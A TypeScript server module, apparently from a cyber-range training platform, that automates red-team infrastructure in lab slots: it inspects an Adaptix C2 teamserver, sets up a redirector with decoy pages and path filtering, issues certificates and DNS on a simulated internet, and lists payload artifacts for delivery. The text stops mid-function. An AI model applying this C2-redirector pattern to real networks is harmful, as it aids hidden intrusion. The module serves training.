import "server-only"

import { createHash, randomBytes } from "crypto"
import {
  adaptixCreateListener,
  adaptixGenerateReflectraPayload,
  adaptixInspect,
  adaptixStopListener,
  findAdaptixKaliVm,
  type AdaptixAgentSummary,
  type AdaptixListenerSummary,
} from "@/lib/exercise/adaptix-client"
import type { AdaptixState } from "@/lib/exercise/red-infra-readiness"
import {
  findFakeInternetVm,
  inspectFakeInternetVm,
} from "@/lib/exercise/emulation"
import { canReceiveDelivery } from "@/lib/exercise/effect-targets"
import { execGuestPythonJson } from "@/lib/exercise/guest-exec-json"
import {
  buildAdaptixAgentGenerateConfig,
  buildBeaconHttpListenerConfig,
  isValidArtifactFileName,
  isValidArtifactId,
  isValidListenerName,
  normalizeArtifactManifest,
  parseAllowedPathsInput,
  publishNameForArtifact,
  slotArtifactDirName,
  validateDomainInput,
  validateListenerPort,
  validateRedirectUrl,
  type PayloadArtifactFile,
  type PayloadArtifactManifest,
  RED_INFRA_DEFAULT_LISTENER_PORT,
} from "@/lib/exercise/red-infra-schema"
import { resolveExerciseProxmoxCredentials } from "@/lib/exercise/service-auth"
import { listExerciseVms } from "@/lib/exercise/store"
import type { ExerciseSlot, ExerciseVm, ExerciseVmOs, ExerciseVmZone } from "@/lib/exercise/types"
import { proxmoxGuestExec } from "@/lib/proxmox/proxmox-guest-agent"

const ARTIFACT_ROOT = "/opt/lux-reflectra-artifacts"
const REDIRECTOR_APPLY = "/usr/local/sbin/lux-redirector-apply"
const REDIRECTOR_STATE_FILE = "/opt/lux-redirector/state.json"
const REDIRECTOR_ARTIFACTS_DIR = "/opt/lux-redirector/artifacts"
const ARTIFACT_CHUNK_SIZE = 128 * 1024
// Writes travel in the guest agent's `input-data`: base64 of this, plus the JSON around it, must fit.
const ARTIFACT_WRITE_CHUNK_SIZE = 45 * 1024
const MAX_ARTIFACT_FILE_BYTES = 64 * 1024 * 1024

export type RedInfraErrorCode = "invalid" | "conflict" | "not_found" | "upstream" | "not_published"

export interface RedInfraFailure {
  ok: false
  code: RedInfraErrorCode
  error: string
}

export type RedInfraResult<T = Record<string, unknown>> = ({ ok: true } & T) | RedInfraFailure

function failure(code: RedInfraErrorCode, error: string): RedInfraFailure {
  return { ok: false, code, error }
}

function isIpv4(value: unknown): value is string {
  if (typeof value !== "string") return false
  const parts = value.trim().split(".")
  if (parts.length !== 4) return false
  return parts.every((part) => /^\d{1,3}$/.test(part) && Number(part) >= 0 && Number(part) <= 255)
}

export function findRedirectorVm(vms: ExerciseVm[]): ExerciseVm | null {
  return (
    vms.find((vm) => vm.roleTag === "redirector") ??
    vms.find((vm) => /(^|[-_])(cdn|redirector)\d*(?=$|[-_])/i.test(vm.name)) ??
    vms.find((vm) => /\bcdn-edge\b/i.test(vm.name)) ??
    null
  )
}

function asString(value: unknown): string {
  return typeof value === "string" ? value : value === null || value === undefined ? "" : String(value)
}

function asStringArray(value: unknown): string[] {
  return Array.isArray(value) ? value.map((item) => asString(item)).filter(Boolean) : []
}

export interface RedirectorDomainSummary {
  domain: string
  mode: "https-terminate" | "redirect"
  allowed_paths: string[]
  upstream_scheme: string | null
  upstream_host: string | null
  upstream_port: number | null
  redirect_url: string | null
  decoy: { title: string; headline: string; body: string } | null
}

export interface RedirectorArtifactSummary {
  name: string
  size: number
}

export interface RedirectorStatus {
  present: boolean
  vmName: string | null
  vmProxmoxId: number | null
  ip: string | null
  reachable: boolean
  nginxActive: boolean
  domains: RedirectorDomainSummary[]
  artifacts: RedirectorArtifactSummary[]
  error: string | null
}

function normalizeRedirectorStatus(
  rawDomains: unknown,
  rawArtifacts: unknown,
): Pick<RedirectorStatus, "domains" | "artifacts"> {
  const domains: RedirectorDomainSummary[] = []
  if (Array.isArray(rawDomains)) {
    for (const item of rawDomains) {
      if (!item || typeof item !== "object") continue
      const row = item as Record<string, unknown>
      const domain = asString(row.domain).trim().toLowerCase()
      if (!domain) continue
      const decoyRaw = row.decoy && typeof row.decoy === "object" ? (row.decoy as Record<string, unknown>) : null
      const portNum = Number(row.upstream_port)
      domains.push({
        domain,
        mode: row.mode === "redirect" ? "redirect" : "https-terminate",
        allowed_paths: asStringArray(row.allowed_paths),
        upstream_scheme: typeof row.upstream_scheme === "string" ? row.upstream_scheme : null,
        upstream_host: typeof row.upstream_host === "string" ? row.upstream_host : null,
        upstream_port: Number.isInteger(portNum) && portNum > 0 ? portNum : null,
        redirect_url: typeof row.redirect_url === "string" ? row.redirect_url : null,
        decoy: decoyRaw
          ? {
              title: asString(decoyRaw.title),
              headline: asString(decoyRaw.headline),
              body: asString(decoyRaw.body),
            }
          : null,
      })
    }
  }
  const artifacts: RedirectorArtifactSummary[] = []
  if (Array.isArray(rawArtifacts)) {
    for (const item of rawArtifacts) {
      if (!item || typeof item !== "object") continue
      const row = item as Record<string, unknown>
      const name = asString(row.name)
      const size = Number(row.size)
      if (!isValidArtifactFileName(name)) continue
      if (!Number.isFinite(size) || size < 0) continue
      artifacts.push({ name, size: Math.round(size) })
    }
  }
  return { domains, artifacts }
}

const REDIRECTOR_STATUS_SCRIPT = [
  "import json, pathlib, subprocess, sys",
  `apply = ${JSON.stringify(REDIRECTOR_APPLY)}`,
  "if not pathlib.Path(apply).is_file():",
  "  print(json.dumps({'ok': False, 'error': 'Redirector helper is not installed (/usr/local/sbin/lux-redirector-apply missing). Deploy the ludus_redirector role on the redirector VM.'}))",
  "  sys.exit(0)",
  "try:",
  "  proc = subprocess.run([apply, '--status'], capture_output=True, text=True, timeout=15)",
  "except Exception as e:",
  "  print(json.dumps({'ok': False, 'error': 'Redirector status failed: ' + str(e)[:300]}))",
  "  sys.exit(0)",
  "out = None",
  "for line in reversed((proc.stdout or '').splitlines()):",
  "  line = line.strip()",
  "  if not line:",
  "    continue",
  "  try:",
  "    out = json.loads(line)",
  "    break",
  "  except Exception:",
  "    pass",
  "if proc.returncode != 0 or not isinstance(out, dict) or out.get('ok') is not True:",
  "  raw = ''",
  "  for line in reversed((proc.stderr or proc.stdout or '').splitlines()):",
  "    line = line.strip()",
  "    if not line:",
  "      continue",
  "    raw = line",
  "    try:",
  "      obj = json.loads(line)",
  "      if isinstance(obj, dict) and obj.get('error'):",
  "        raw = str(obj['error'])",
  "    except Exception:",
  "      pass",
  "    break",
  "  print(json.dumps({'ok': False, 'error': 'Redirector status failed: ' + (raw or ('exit ' + str(proc.returncode)))[-400:]}))",
  "  sys.exit(0)",
  "print(json.dumps({'ok': True, 'nginxActive': bool(out.get('nginxActive')), 'domains': out.get('domains') or [], 'artifacts': out.get('artifacts') or []}))",
].join("\n")

async function inspectRedirector(vm: ExerciseVm | null): Promise<RedirectorStatus> {
  const base: RedirectorStatus = {
    present: Boolean(vm),
    vmName: vm?.name ?? null,
    vmProxmoxId: vm?.proxmoxId ?? null,
    ip: vm && isIpv4(vm.ip) ? vm.ip.trim() : null,
    reachable: false,
    nginxActive: false,
    domains: [],
    artifacts: [],
    error: null,
  }
  if (!vm) {
    return {
      ...base,
      error: "No redirector VM is mapped in this slot. Deploy the training blueprint (cdn01 on VLAN 50) and sync VMs.",
    }
  }
  const res = await execGuestPythonJson<{
    nginxActive?: unknown
    domains?: unknown
    artifacts?: unknown
  }>(vm.proxmoxId, REDIRECTOR_STATUS_SCRIPT, undefined, { timeoutMs: 20_000 })
  if (!res.ok) {
    return { ...base, error: res.error || "Redirector VM is unreachable." }
  }
  const normalized = normalizeRedirectorStatus(res.data?.domains, res.data?.artifacts)
  return {
    ...base,
    reachable: true,
    nginxActive: res.data?.nginxActive === true,
    domains: normalized.domains,
    artifacts: normalized.artifacts,
  }
}

const REDIRECTOR_APPLY_SCRIPT = [
  "import json, pathlib, subprocess, sys",
  "cfg = json.loads(sys.stdin.read())",
  "entry = cfg['entry']",
  `apply = ${JSON.stringify(REDIRECTOR_APPLY)}`,
  "if not pathlib.Path(apply).is_file():",
  "  print(json.dumps({'ok': False, 'error': 'Redirector helper is not installed (/usr/local/sbin/lux-redirector-apply missing). Deploy the ludus_redirector role on the redirector VM.'}))",
  "  sys.exit(0)",
  "state_path = pathlib.Path(" + JSON.stringify(REDIRECTOR_STATE_FILE) + ")",
  "try:",
  "  state = json.loads(state_path.read_text('utf-8')) if state_path.exists() else {'domains': []}",
  "except Exception:",
  "  state = {'domains': []}",
  "if not isinstance(state, dict) or not isinstance(state.get('domains'), list):",
  "  state = {'domains': []}",
  "domain = entry['domain']",
  "old = [d for d in state['domains'] if isinstance(d, dict)]",
  "replaced = any(d.get('domain') == domain for d in old)",
  "new_domains = [d for d in old if d.get('domain') != domain] + [entry]",
  "new_state = {'domains': new_domains}",
  "try:",
  "  proc = subprocess.run([apply, '--write'], input=json.dumps(new_state), text=True, capture_output=True, timeout=45)",
  "except Exception as e:",
  "  print(json.dumps({'ok': False, 'error': 'Redirector apply failed: ' + str(e)[:300]}))",
  "  sys.exit(0)",
  "out = None",
  "if proc.returncode == 0:",
  "  for line in reversed((proc.stdout or '').splitlines()):",
  "    line = line.strip()",
  "    if not line:",
  "      continue",
  "    try:",
  "      out = json.loads(line)",
  "      break",
  "    except Exception:",
  "      pass",
  "if proc.returncode != 0 or not isinstance(out, dict) or out.get('ok') is not True:",
  "  raw = ''",
  "  for line in reversed((proc.stderr or proc.stdout or '').splitlines()):",
  "    line = line.strip()",
  "    if not line:",
  "      continue",
  "    raw = line",
  "    try:",
  "      obj = json.loads(line)",
  "      if isinstance(obj, dict) and obj.get('error'):",
  "        raw = str(obj['error'])",
  "    except Exception:",
  "      pass",
  "    break",
  "  print(json.dumps({'ok': False, 'error': 'Redirector apply failed: ' + (raw or ('exit ' + str(proc.returncode)))[-400:]}))",
  "  sys.exit(0)",
  "print(json.dumps({'ok': True, 'replaced': replaced, 'changed': bool(out.get('changed')), 'reloaded': bool(out.get('reloaded')), 'nginxActive': bool(out.get('nginxActive'))}))",
].join("\n")

const REDIRECTOR_REMOVE_SCRIPT = [
  "import json, pathlib, subprocess, sys",
  "cfg = json.loads(sys.stdin.read())",
  "domain = cfg['domain']",
  `apply = ${JSON.stringify(REDIRECTOR_APPLY)}`,
  "if not pathlib.Path(apply).is_file():",
  "  print(json.dumps({'ok': False, 'error': 'Redirector helper is not installed (/usr/local/sbin/lux-redirector-apply missing). Deploy the ludus_redirector role on the redirector VM.'}))",
  "  sys.exit(0)",
  "state_path = pathlib.Path(" + JSON.stringify(REDIRECTOR_STATE_FILE) + ")",
  "try:",
  "  state = json.loads(state_path.read_text('utf-8')) if state_path.exists() else {'domains': []}",
  "except Exception:",
  "  state = {'domains': []}",
  "domains = state.get('domains') if isinstance(state, dict) and isinstance(state.get('domains'), list) else []",
  "kept = [d for d in domains if isinstance(d, dict) and d.get('domain') != domain]",
  "removed = len(kept) != len(domains)",
  "try:",
  "  proc = subprocess.run([apply, '--write'], input=json.dumps({'domains': kept}), text=True, capture_output=True, timeout=45)",
  "except Exception as e:",
  "  print(json.dumps({'ok': False, 'error': 'Redirector remove failed: ' + str(e)[:300]}))",
  "  sys.exit(0)",
  "out = None",
  "if proc.returncode == 0:",
  "  for line in reversed((proc.stdout or '').splitlines()):",
  "    line = line.strip()",
  "    if not line:",
  "      continue",
  "    try:",
  "      out = json.loads(line)",
  "      break",
  "    except Exception:",
  "      pass",
  "if proc.returncode != 0 or not isinstance(out, dict) or out.get('ok') is not True:",
  "  raw = (proc.stderr or proc.stdout or '').strip().splitlines()",
  "  msg = raw[-1] if raw else ('exit ' + str(proc.returncode))",
  "  try:",
  "    obj = json.loads(msg)",
  "    if isinstance(obj, dict) and obj.get('error'):",
  "      msg = str(obj['error'])",
  "  except Exception:",
  "    pass",
  "  print(json.dumps({'ok': False, 'error': 'Redirector remove failed: ' + msg[-400:]}))",
  "  sys.exit(0)",
  "print(json.dumps({'ok': True, 'removed': removed, 'nginxActive': bool(out.get('nginxActive'))}))",
].join("\n")

async function applyRedirectorDomain(
  vm: ExerciseVm,
  entry: Record<string, unknown>,
): Promise<RedInfraResult<{ replaced: boolean; changed: boolean; reloaded: boolean; nginxActive: boolean }>> {
  const res = await execGuestPythonJson<{
    replaced?: unknown
    changed?: unknown
    reloaded?: unknown
    nginxActive?: unknown
  }>(vm.proxmoxId, REDIRECTOR_APPLY_SCRIPT, { entry }, { timeoutMs: 70_000 })
  if (!res.ok) return failure("upstream", res.error || "Redirector apply failed.")
  return {
    ok: true,
    replaced: res.data?.replaced === true,
    changed: res.data?.changed === true,
    reloaded: res.data?.reloaded === true,
    nginxActive: res.data?.nginxActive === true,
  }
}

async function removeRedirectorDomain(
  vm: ExerciseVm,
  domain: string,
): Promise<RedInfraResult<{ removed: boolean }>> {
  const res = await execGuestPythonJson<{ removed?: unknown }>(
    vm.proxmoxId,
    REDIRECTOR_REMOVE_SCRIPT,
    { domain },
    { timeoutMs: 70_000 },
  )
  if (!res.ok) return failure("upstream", res.error || "Redirector remove failed.")
  return { ok: true, removed: res.data?.removed === true }
}

const HOLLOWNET_ENSURE_DNS_CERT_SCRIPT = [
  "import json, pathlib, sys, urllib.request, urllib.parse, urllib.error",
  "cfg = json.loads(sys.stdin.read())",
  "domain = cfg['domain']",
  "address = cfg['address']",
  "base = 'http://127.0.0.1:80'",
  "ctrl_host = 'hollownet.net'",
  "def fail(msg):",
  "  print(json.dumps({'ok': False, 'error': msg}))",
  "  sys.exit(0)",
  "def call(method, path, form=None):",
  "  headers = {'Host': ctrl_host}",
  "  body = None",
  "  if form is not None:",
  "    body = urllib.parse.urlencode(form).encode('utf-8')",
  "    headers['Content-Type'] = 'application/x-www-form-urlencoded'",
  "  req = urllib.request.Request(base + path, data=body, headers=headers, method=method)",
  "  try:",
  "    with urllib.request.urlopen(req, timeout=15) as resp:",
  "      return resp.status, resp.read().decode('utf-8', 'replace')",
  "  except urllib.error.HTTPError as e:",
  "    return e.code, e.read().decode('utf-8', 'replace')",
  "  except Exception as e:",
  "    fail('Hollownet control panel is unreachable on the Fake Internet VM: ' + str(e)[:200])",
  "dns_path = pathlib.Path('/var/lib/hollownet/state/control/dns.json')",
  "previous = None",
  "try:",
  "  dns_data = json.loads(dns_path.read_text('utf-8'))",
  "  if isinstance(dns_data, dict) and isinstance(dns_data.get(domain), str):",
  "    previous = dns_data[domain]",
  "except Exception:",
  "  pass",
  "st, _ = call('POST', '/cert', {'host': domain})",
  "if st >= 400:",
  "  fail('Hollownet could not issue a certificate for ' + domain + ' (HTTP ' + str(st) + ').')",
  "st, cert = call('GET', '/cert/download?' + urllib.parse.urlencode({'host': domain, 'which': 'cert'}))",
  "if st != 200 or 'BEGIN CERTIFICATE' not in cert:",
  "  fail('Hollownet certificate download failed (HTTP ' + str(st) + '). If the control panel has a token configured, remove it for exercise use.')",
  "st, key = call('GET', '/cert/download?' + urllib.parse.urlencode({'host': domain, 'which': 'key'}))",
  "if st != 200 or 'PRIVATE KEY' not in key:",
  "  fail('Hollownet private key download failed (HTTP ' + str(st) + '). If the control panel has a token configured, remove it for exercise use.')",
  "st, _ = call('POST', '/dns', {'name': domain, 'address': address})",
  "if st >= 400:",
  "  fail('Hollownet DNS update failed (HTTP ' + str(st) + ').')",
  "try:",
  "  dns_now = json.loads(dns_path.read_text('utf-8'))",
  "  if isinstance(dns_now, dict) and dns_now.get(domain) != address:",
  "    fail('Hollownet did not persist the DNS record for ' + domain + '. Confirm the control panel has no token configured.')",
  "except FileNotFoundError:",
  "  pass",
  "except Exception:",
  "  pass",
  "print(json.dumps({'ok': True, 'certPem': cert.strip() + chr(10), 'keyPem': key.strip() + chr(10), 'previousDns': previous}))",
].join("\n")

async function ensureHollownetDnsAndCert(
  inetVm: ExerciseVm,
  domain: string,
  address: string,
): Promise<RedInfraResult<{ certPem: string; keyPem: string; previousDns: string | null }>> {
  const res = await execGuestPythonJson<{
    certPem?: unknown
    keyPem?: unknown
    previousDns?: unknown
  }>(inetVm.proxmoxId, HOLLOWNET_ENSURE_DNS_CERT_SCRIPT, { domain, address }, { timeoutMs: 35_000 })
  if (!res.ok) return failure("upstream", res.error || "Could not register redirector domain on Hollownet.")
  const certPem = typeof res.data?.certPem === "string" ? res.data.certPem : ""
  const keyPem = typeof res.data?.keyPem === "string" ? res.data.keyPem : ""
  if (!certPem.includes("BEGIN CERTIFICATE") || !keyPem.includes("PRIVATE KEY")) {
    return failure("upstream", "Hollownet returned an incomplete certificate or key.")
  }
  const previousDns =
    typeof res.data?.previousDns === "string" && isIpv4(res.data.previousDns)
      ? res.data.previousDns.trim()
      : null
  return { ok: true, certPem, keyPem, previousDns }
}

const HOLLOWNET_SET_DNS_SCRIPT = [
  "import json, sys, urllib.request, urllib.parse, urllib.error",
  "cfg = json.loads(sys.stdin.read())",
  "domain = cfg['domain']",
  "address = cfg.get('address')",
  "base = 'http://127.0.0.1:80'",
  "def call(path, form):",
  "  req = urllib.request.Request(base + path, data=urllib.parse.urlencode(form).encode('utf-8'), headers={'Host': 'hollownet.net', 'Content-Type': 'application/x-www-form-urlencoded'}, method='POST')",
  "  try:",
  "    with urllib.request.urlopen(req, timeout=15) as resp:",
  "      return resp.status",
  "  except urllib.error.HTTPError as e:",
  "    return e.code",
  "  except Exception as e:",
  "    print(json.dumps({'ok': False, 'error': str(e)[:200]}))",
  "    sys.exit(0)",
  "if address:",
  "  st = call('/dns', {'name': domain, 'address': address})",
  "else:",
  "  st = call('/dns/delete', {'name': domain})",
  "if st >= 400:",
  "  print(json.dumps({'ok': False, 'error': 'Hollownet DNS update failed (HTTP ' + str(st) + ').'}))",
  "  sys.exit(0)",
  "print(json.dumps({'ok': True}))",
].join("\n")

async function restoreHollownetDns(
  inetVm: ExerciseVm,
  domain: string,
  address: string | null,
): Promise<boolean> {
  const res = await execGuestPythonJson(
    inetVm.proxmoxId,
    HOLLOWNET_SET_DNS_SCRIPT,
    { domain, address },
    { timeoutMs: 20_000 },
  )
  return res.ok
}

const GUEST_PRIMARY_IP_SCRIPT = [
  "import json, socket",
  "ip = ''",
  "try:",
  "  s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)",
  "  s.connect(('10.255.255.255', 1))",
  "  ip = s.getsockname()[0]",
  "  s.close()",
  "except Exception:",
  "  ip = ''",
  "print(json.dumps({'ok': True, 'ip': ip}))",
].join("\n")

async function resolveVmIp(vm: ExerciseVm): Promise<string | null> {
  if (isIpv4(vm.ip)) return vm.ip.trim()
  const res = await execGuestPythonJson<{ ip?: unknown }>(vm.proxmoxId, GUEST_PRIMARY_IP_SCRIPT, undefined, {
    timeoutMs: 10_000,
  })
  if (res.ok && isIpv4(res.data?.ip)) return res.data.ip.trim()
  return null
}

export interface RedInfraTarget {
  proxmoxId: number
  name: string
  ip: string | null
  os: ExerciseVmOs
  zone: ExerciseVmZone
  roleTag: string | null
}

export interface RedInfraArtifactFile extends PayloadArtifactFile {
  publishName: string
  published: boolean
}

export interface RedInfraArtifact extends Omit<PayloadArtifactManifest, "files"> {
  files: RedInfraArtifactFile[]
}

export interface SlotRedInfraInspection {
  slotId: string
  slotName: string
  rangeId: string
  checkedAt: number
  adaptix: {
    present: boolean
    vmName: string | null
    vmProxmoxId: number | null
    ip: string | null
    state: AdaptixState
    payloadBuilder: boolean | null
    reachable: boolean
    error: string | null
    listeners: AdaptixListenerSummary[]
    agents: AdaptixAgentSummary[]
  }
  redirector: RedirectorStatus
  fakeInternet: {
    present: boolean
    vmName: string | null
    vmProxmoxId: number | null
    ip: string | null
    reachable: boolean
    serviceActive: boolean
    caReady: boolean
    error: string | null
  }
  artifacts: RedInfraArtifact[]
  targets: RedInfraTarget[]
}

const KALI_LIST_MANIFESTS_SCRIPT = [
  "import json, pathlib, sys",
  "cfg = json.loads(sys.stdin.read())",
  "root = pathlib.Path(" + JSON.stringify(ARTIFACT_ROOT) + ") / cfg['slotDir']",
  "items = []",
  "if root.is_dir():",
  "  for d in sorted(root.iterdir(), key=lambda p: p.name):",
  "    if not d.is_dir():",
  "      continue",
  "    mf = d / 'manifest.json'",
  "    if not mf.is_file():",
  "      continue",
  "    try:",
  "      data = json.loads(mf.read_text('utf-8'))",
  "      if isinstance(data, dict):",
  "        items.append(data)",
  "    except Exception:",
  "      pass",
  "items.sort(key=lambda x: int(x.get('createdAt') or 0), reverse=True)",
  "print(json.dumps({'ok': True, 'manifests': items}))",
].join("\n")

const KALI_LOAD_MANIFEST_SCRIPT = [
  "import json, pathlib, sys",
  "cfg = json.loads(sys.stdin.read())",
  "root = pathlib.Path(" + JSON.stringify(ARTIFACT_ROOT) + ") / cfg['slotDir'] / cfg['artifactId']",
  "mf = root / 'manifest.json'",
  "if not mf.is_file():",
  "  print(json.dumps({'ok': False, 'error': 'Payload artifact not found on kali01.'}))",
  "  sys.exit(0)",
  "try:",
  "  data = json.loads(mf.read_text('utf-8'))",
  "except Exception as e:",
  "  print(json.dumps({'ok': False, 'error': 'Payload artifact manifest is malformed: ' + str(e)[:200]}))",
  "  sys.exit(0)",
  "print(json.dumps({'ok': True, 'manifest': data}))",
].join("\n")

async function listPayloadManifests(kaliVm: ExerciseVm, slotId: string): Promise<PayloadArtifactManifest[]> {
  const res = await execGuestPythonJson<{ manifests?: unknown }>(
    kaliVm.proxmoxId,
    KALI_LIST_MANIFESTS_SCRIPT,
    { slotDir: slotArtifactDirName(slotId) },
    { timeoutMs: 20_000 },
  )
  if (!res.ok || !Array.isArray(res.data?.manifests)) return []
  const out: PayloadArtifactManifest[] = []
  for (const raw of res.data.manifests) {
    const manifest = normalizeArtifactManifest(raw, { slotId })
    if (manifest) out.push(manifest)
  }
  out.sort((a, b) => b.createdAt - a.createdAt)
  return out
}

async function loadPayloadManifest(
  kaliVm: ExerciseVm,
  slotId: string,
  artifactId: string,
): Promise<RedInfraResult<{ manifest: PayloadArtifactManifest }>> {
  if (!isValidArtifactId(artifactId)) return failure("invalid", "Invalid payload artifact id.")
  const res = await execGuestPythonJson<{ manifest?: unknown }>(
    kaliVm.proxmoxId,
    KALI_LOAD_MANIFEST_SCRIPT,
    { slotDir: slotArtifactDirName(slotId), artifactId },
    { timeoutMs: 15_000 },
  )
  if (!res.ok) {
    const msg = res.error || "Could not read payload artifact manifest."
    return failure(/not found/i.test(msg) ? "not_found" : "upstream", msg)
  }
  const manifest = normalizeArtifactManifest(res.data?.manifest, { slotId, artifactId })
  if (!manifest) return failure("upstream", "Payload artifact manifest is invalid.")
  return { ok: true, manifest }
}

const KALI_READ_CHUNK_SCRIPT = [
  "import base64, json, pathlib, sys",
  "cfg = json.loads(sys.stdin.read())",
  "root = (pathlib.Path(" + JSON.stringify(ARTIFACT_ROOT) + ") / cfg['slotDir'] / cfg['artifactId']).resolve()",
  "path = (root / cfg['fileName']).resolve()",
  "try:",
  "  path.relative_to(root)",
  "except ValueError:",
  "  print(json.dumps({'ok': False, 'error': 'Invalid artifact path.'}))",
  "  sys.exit(0)",
  "if not path.is_file():",
  "  print(json.dumps({'ok': False, 'error': 'Artifact file not found on kali01.'}))",
  "  sys.exit(0)",
  "offset = max(0, int(cfg.get('offset') or 0))",
  "length = max(1, int(cfg.get('length') or 1))",
  "size = path.stat().st_size",
  "with path.open('rb') as f:",
  "  f.seek(offset)",
  "  chunk = f.read(length)",
  "print(json.dumps({'ok': True, 'data': base64.b64encode(chunk).decode('ascii'), 'size': size, 'read': len(chunk)}))",
].join("\n")

async function readKaliArtifactChunk(
  kaliVm: ExerciseVm,
  slotId: string,
  artifactId: string,
  fileName: string,
  offset: number,
  length: number,
): Promise<RedInfraResult<{ data: Buffer; size: number }>> {
  const res = await execGuestPythonJson<{ data?: unknown; size?: unknown }>(
    kaliVm.proxmoxId,
    KALI_READ_CHUNK_SCRIPT,
    {
      slotDir: slotArtifactDirName(slotId),
      artifactId,
      fileName,
      offset,
      length,
    },
    { timeoutMs: 20_000 },
  )
  if (!res.ok) return failure("upstream", res.error || "Could not read artifact file from kali01.")
  const raw = typeof res.data?.data === "string" ? res.data.data : ""
  const size = Number(res.data?.size)
  if (!Number.isFinite(size) || size < 0) return failure("upstream", "Kali01 returned an invalid artifact size.")
  try {
    return { ok: true, data: Buffer.from(raw, "base64"), size }
  } catch {
    return failure("upstream", "Kali01 returned unreadable artifact bytes.")
  }
}

export async function inspectSlotRedInfra(slot: ExerciseSlot): Promise<SlotRedInfraInspection> {
  const vms = listExerciseVms(slot.exerciseId, slot.id)
  const kali = findAdaptixKaliVm(vms)
  const redirectorVm = findRedirectorVm(vms)
  const inetVm = findFakeInternetVm(vms)

  const [adaptixSnapshot, redirector, fakeInternetRaw, manifests] = await Promise.all([
    kali
      ? adaptixInspect(kali)
      : Promise.resolve({
          reachable: false,
          installed: null,
          payloadBuilder: null,
          error: "No Kali/Adaptix VM is mapped in this slot.",
          listeners: [],
          agents: [],
        }),
    inspectRedirector(redirectorVm),
    inetVm ? inspectFakeInternetVm(inetVm) : Promise.resolve(null),
    kali ? listPayloadManifests(kali, slot.id) : Promise.resolve([] as PayloadArtifactManifest[]),
  ])

  const redirectorArtifactSizes = new Map(redirector.artifacts.map((a) => [a.name, a.size]))
  const artifacts: RedInfraArtifact[] = manifests.map((manifest) => ({
    ...manifest,
    files: manifest.files.map((file) => {
      const publishName = publishNameForArtifact(manifest.id, file.name)
      return {
        ...file,
        publishName,
        published: redirectorArtifactSizes.get(publishName) === file.size,
      }
    }),
  }))

  const targets: RedInfraTarget[] = vms
    .filter(canReceiveDelivery)
    .map((vm) => ({
      proxmoxId: vm.proxmoxId,
      name: vm.name,
      ip: vm.ip,
      os: vm.os,
      zone: vm.zone,
      roleTag: vm.roleTag,
    }))
    .sort((a, b) => a.zone.localeCompare(b.zone) || a.name.localeCompare(b.name))

  return {
    slotId: slot.id,
    slotName: slot.name,
    rangeId: slot.rangeId,
    checkedAt: Date.now(),
    adaptix: {
      present: Boolean(kali),
      vmName: kali?.name ?? null,
      vmProxmoxId: kali?.proxmoxId ?? null,
      ip: kali?.ip ?? null,
      state: !kali
        ? "no_vm"
        : adaptixSnapshot.reachable
          ? "ready"
          : adaptixSnapshot.installed === false
            ? "not_installed"
            : "unreachable",
      payloadBuilder: adaptixSnapshot.payloadBuilder,
      reachable: adaptixSnapshot.reachable,
      error: adaptixSnapshot.error,
      listeners: adaptixSnapshot.listeners,
      agents: adaptixSnapshot.agents,
    },
    redirector,
    fakeInternet: {
      present: Boolean(inetVm),
      vmName: inetVm?.name ?? fakeInternetRaw?.vmName ?? null,
      vmProxmoxId: inetVm?.proxmoxId ?? fakeInternetRaw?.vmProxmoxId ?? null,
      ip: inetVm?.ip ?? fakeInternetRaw?.ip ?? null,
      reachable: fakeInternetRaw?.reachable ?? false,
      serviceActive: fakeInternetRaw?.serviceActive ?? false,
      caReady: fakeInternetRaw?.caReady ?? false,
      error: fakeInternetRaw?.error ?? (inetVm ? null : "No Fake Internet (Hollownet) VM is mapped in this slot."),
    },
    artifacts,
    targets,
  }
}

export interface ApplyRedirectorInput {
  domain?: unknown
  mode?: unknown
  listenerName?: unknown
  listenerPort?: unknown
  allowedPaths?: unknown
  userAgents?: unknown
  decoyTitle?: unknown
  decoyHeadline?: unknown
  decoyBody?: unknown
  redirectUrl?: unknown
  createListener?: unknown
}

export async function applyRedirector(
  slot: ExerciseSlot,
  input: ApplyRedirectorInput,
): Promise<
  RedInfraResult<{
    domain: string
    mode: "https-terminate" | "redirect"
    httpsBase: string
    listener: AdaptixListenerSummary | null
    redirector: { replaced: boolean; changed: boolean; reloaded: boolean; nginxActive: boolean }
  }>
> {
  const domainRes = validateDomainInput(input.domain)
  if (!domainRes.ok) return failure("invalid", domainRes.error)
  const domain = domainRes.domain

  const modeRaw = typeof input.mode === "string" ? input.mode.trim().toLowerCase() : "https-terminate"
  if (modeRaw !== "https-terminate" && modeRaw !== "redirect") {
    return failure("invalid", "mode must be https-terminate or redirect.")
  }
  const mode = modeRaw as "https-terminate" | "redirect"
  const wantsListener = mode === "https-terminate" && input.createListener !== false

  let allowedPaths: string[] = []
  let listenerPort = RED_INFRA_DEFAULT_LISTENER_PORT
  let listenerName = ""
  if (mode === "https-terminate") {
    const pathsRes = parseAllowedPathsInput(input.allowedPaths)
    if (!pathsRes.ok) return failure("invalid", pathsRes.error)
    allowedPaths = pathsRes.paths
    const portRes = validateListenerPort(input.listenerPort)
    if (!portRes.ok) return failure("invalid", portRes.error)
    listenerPort = portRes.port
    if (wantsListener) {
      listenerName = typeof input.listenerName === "string" ? input.listenerName.trim() : ""
      if (!isValidListenerName(listenerName)) {
        return failure(
          "invalid",
          "Listener name must be 1-64 characters using letters, digits, underscore, or hyphen.",
        )
      }
    }
  }
  let redirectUrl = ""
  if (mode === "redirect") {
    const urlRes = validateRedirectUrl(input.redirectUrl)
    if (!urlRes.ok) return failure("invalid", urlRes.error)
    redirectUrl = urlRes.url
  }

  const vms = listExerciseVms(slot.exerciseId, slot.id)
  const kali = findAdaptixKaliVm(vms)
  const redirectorVm = findRedirectorVm(vms)
  const inetVm = findFakeInternetVm(vms)
  if (!redirectorVm) {
    return failure(
      "not_found",
      "No redirector VM is mapped in this slot. Deploy the training blueprint (cdn01 on VLAN 50) and sync VMs.",
    )
  }
  if (!inetVm) {
    return failure("not_found", "No Fake Internet (Hollownet) VM is mapped in this slot; TLS certificates and DNS pinning are unavailable.")
  }
  if (mode === "https-terminate" && !kali) {
    return failure("not_found", "No Kali/Adaptix VM is mapped in this slot.")
  }

  if (wantsListener && kali) {
    const preflight = await adaptixInspect(kali)
    if (!preflight.reachable) {
      return failure("upstream", preflight.error || "Adaptix teamserver is unreachable on kali01.")
    }
    const portConflict = preflight.listeners.find(
      (l) => l.name !== listenerName && Number(l.bindPort) === listenerPort,
    )
    if (portConflict) {
      return failure(
        "conflict",
        `Port ${listenerPort} is already used by Adaptix listener ${portConflict.name}. Choose another port.`,
      )
    }
  }

